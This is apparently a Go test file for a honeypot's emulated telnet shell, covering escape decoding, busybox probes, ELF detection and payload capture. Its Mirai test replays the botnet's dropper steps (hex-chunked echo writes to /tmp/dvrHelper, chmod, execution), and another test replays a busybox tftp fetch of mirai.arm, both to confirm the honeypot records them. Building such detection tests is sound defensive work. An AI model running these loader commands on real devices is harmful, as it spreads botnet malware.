package tcp

import (
	"bytes"
	"fmt"
	"strings"
	"testing"
)

func TestUnescapeC(t *testing.T) {
	cases := map[string]string{
		`\x7f\x45\x4c\x46`: "\x7fELF",
		`a\nb\tc`:          "a\nb\tc",
		`\\x41`:            `\x41`,
		`\0101\101`:        "AA",
		`\x4`:              "\x04",
		`\x`:               `\x`,
		`\q`:               `\q`,
		`\xff\x00`:         "\xff\x00",
	}
	for in, want := range cases {
		if got := unescapeC(in); got != want {
			t.Errorf("%q: got %q want %q", in, got, want)
		}
	}
}

func TestBusyboxProbeAndMergedUsr(t *testing.T) {
	sh, _ := newTestShell(t, "root")
	if got := run(sh, "/bin/busybox ECCHI"); got != "ECCHI: applet not found\n" {
		t.Fatalf("got %q", got)
	}
	if got := run(sh, "/bin/busybox echo -e '\\x6b\\x61\\x6d\\x69'"); got != "kami\n" {
		t.Fatalf("got %q", got)
	}
	if got := run(sh, "busybox | head -1"); !strings.HasPrefix(got, "BusyBox v1.30.1 (Ubuntu") {
		t.Fatalf("got %q", got)
	}
	if got := run(sh, "ls /bin/busybox /bin/ls; which busybox"); got != "/bin/busybox  /bin/ls\n/usr/bin/busybox\n" {
		t.Fatalf("got %q", got)
	}
	// Bots read /bin/echo to pick the CPU architecture.
	echo := sh.Run("cat /bin/echo")
	if elfMachine(echo) != elfMachineAMD64 || len(echo) != 35120 {
		t.Fatalf("echo: machine %d size %d", elfMachine(echo), len(echo))
	}
	if got := run(sh, "enable | head -2"); !strings.HasPrefix(got, "enable .\n") {
		t.Fatalf("enable: %q", got)
	}
}

func miniELF(machine uint16) []byte {
	b := append([]byte{}, elfStubHeader()...)
	b[18], b[19] = byte(machine), byte(machine>>8)
	return append(b, []byte("\x00\x01\x02\xff payload body\n\x0a\x0d")...)
}

func hexChunks(data []byte, size int) []string {
	var out []string
	for i := 0; i < len(data); i += size {
		end := i + size
		if end > len(data) {
			end = len(data)
		}
		var b strings.Builder
		for _, c := range data[i:end] {
			fmt.Fprintf(&b, `\x%02x`, c)
		}
		out = append(out, b.String())
	}
	return out
}

// The Mirai loader's echo method, step by step.
func TestMiraiEchoLoaderIsCaptured(t *testing.T) {
	sh, events := newTestShell(t, "root")
	sh.CommandEvent = "telnet_command"
	sh.Interactive = true
	for _, l := range []string{"enable", "system", "shell", "sh", "/bin/busybox MIRAI"} {
		sh.Run(l)
	}
	if got := run(sh, "/bin/busybox cat /proc/mounts; /bin/busybox MIRAI"); !strings.Contains(got, "MIRAI: applet not found") {
		t.Fatalf("got %q", got)
	}
	run(sh, "cd /tmp; /bin/busybox echo -e '\\x6b\\x61\\x6d\\x69' > /tmp/.nippon; /bin/busybox cat /tmp/.nippon; /bin/busybox rm /tmp/.nippon")
	if got := run(sh, "/bin/busybox cp /bin/echo dvrHelper; >dvrHelper; /bin/busybox chmod 777 dvrHelper; /bin/busybox MIRAI"); got != "MIRAI: applet not found\n" {
		t.Fatalf("got %q", got)
	}
	bin := miniELF(elfMachineAMD64)
	for _, c := range hexChunks(bin, 16) {
		run(sh, "/bin/busybox echo -ne '"+c+"' >> dvrHelper && /bin/busybox echo -e '\\x45\\x43\\x43\\x48\\x49'")
	}
	data, _ := sh.FS.ReadFile("/tmp/dvrHelper")
	if !bytes.Equal(data, bin) {
		t.Fatalf("rebuilt binary differs: %q", data)
	}
	if got := run(sh, "./dvrHelper telnet.x86; /bin/busybox IHCCO"); got != "IHCCO: applet not found\n" {
		t.Fatalf("got %q", got)
	}
	var caps []map[string]interface{}
	for _, e := range *events {
		if e["event_type"] == "captured_payload" {
			caps = append(caps, e)
		}
	}
	if len(caps) != 1 || caps[0]["source"] != "shell_drop" || caps[0]["file_size"] != len(bin) || caps[0]["vfs_path"] != "/tmp/dvrHelper" {
		t.Fatalf("captures %v", caps)
	}
	// Running it again does not report the same payload twice.
	run(sh, "./dvrHelper")
	n := 0
	for _, e := range *events {
		if e["event_type"] == "captured_payload" {
			n++
		}
	}
	if n != 1 {
		t.Fatalf("%d captures", n)
	}
}

func TestForeignArchFailsLikeTheKernel(t *testing.T) {
	sh, events := newTestShell(t, "root")
	_ = sh.FS.WriteFile("/tmp/x", miniELF(40), false, "root") // ARM
	_ = sh.FS.Chmod("/tmp/x", 0755)
	if got := run(sh, "/tmp/x"); !strings.Contains(got, "cannot execute binary file: Exec format error") {
		t.Fatalf("got %q", got)
	}
	if len(*events) == 0 || (*events)[len(*events)-1]["elf_machine"] != uint16(40) {
		t.Fatalf("ARM payload not captured: %v", *events)
	}
	if got := run(sh, "/bin/ls"); strings.Contains(got, "Exec format") {
		t.Fatal("system binary treated as payload")
	}
}

func TestBusyboxTftpIsRecorded(t *testing.T) {
	sh, events := newTestShell(t, "root")
	got := run(sh, "cd /tmp; /bin/busybox tftp -g -l dvrHelper -r mirai.arm 198.51.100.7")
	if got != "tftp: timeout\n" {
		t.Fatalf("got %q", got)
	}
	last := (*events)[len(*events)-1]
	if last["download_url"] != "tftp://198.51.100.7/mirai.arm" || last["fetch_status"] != "not_fetched_tftp" {
		t.Fatalf("event %v", last)
	}
}

func TestTelnetShellHasNoSSHVariables(t *testing.T) {
	sh := newSessionShell(nil, "root", "203.0.113.9", 4000, nil, "telnet_command", newTermInfo("vt100", 132, 43))
	if _, ok := sh.Vars["SSH_CLIENT"]; ok {
		t.Fatal("SSH_CLIENT in a telnet shell")
	}
}

func TestShellUsesTheClientTerminal(t *testing.T) {
	win := newTermInfo("screen-256color", 111, 37)
	sh := newSessionShell(nil, "root", "203.0.113.9", 4000, nil, "telnet_command", win)
	sh.Interactive = true
	if got := run(sh, `echo $TERM; stty size`); got != "screen-256color\n37 111\n" {
		t.Fatalf("got %q", got)
	}
	win.set("", 150, 50)
	if got := run(sh, "stty size"); got != "50 150\n" {
		t.Fatalf("after resize %q", got)
	}
}
